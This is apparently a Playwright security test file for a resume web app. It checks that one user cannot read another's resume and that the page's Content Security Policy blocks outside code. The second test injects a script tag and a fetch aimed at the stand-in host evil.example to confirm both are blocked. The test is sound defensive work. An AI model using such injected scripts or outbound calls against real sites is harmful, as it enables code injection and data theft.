import { expect, test } from "@playwright/test";
import { makeResume, onboard, open, signUp } from "./helpers";
import { api } from "./stack";

test("someone else's resume is a 404, never their data", async ({ browser }) => {
  const owner = await browser.newPage();
  await onboard(owner);
  await makeResume(owner);
  await open(owner, "/resumes");
  await owner.getByRole("link", { name: "Open My resume" }).click();
  await expect(owner).toHaveURL(/\/resumes\/[\w-]{12}$/);
  const theirs = owner.url();

  const stranger = await (await browser.newContext()).newPage();
  const res = stranger.waitForResponse((r) => r.request().method() === "GET" && r.url() === `${api}/resumes/${theirs.split("/").pop()}`);
  await signUp(stranger);
  await open(stranger, theirs);
  expect((await res).status()).toBe(404);
  await expect(stranger.getByText("Software engineering intern")).toHaveCount(0);
});

test("a script on the page can't load another host's code or send anything to it", async ({ page }) => {
  await page.route("https://evil.example/**", (r) => r.fulfill({ body: "window.pwned = 1", headers: { "Access-Control-Allow-Origin": "*" } }));
  await open(page, "/");
  const blocked = await page.evaluate(async () => {
    const seen: string[] = [];
    document.addEventListener("securitypolicyviolation", (e) => seen.push(e.effectiveDirective));
    await fetch("https://evil.example/x").catch(() => {});
    await new Promise((ok) => {
      const s = Object.assign(document.createElement("script"), { src: "https://evil.example/x.js", onload: ok, onerror: ok });
      document.head.append(s);
    });
    return { seen, pwned: "pwned" in window };
  });
  expect(blocked).toEqual({ seen: ["connect-src", "script-src-elem"], pwned: false });
});
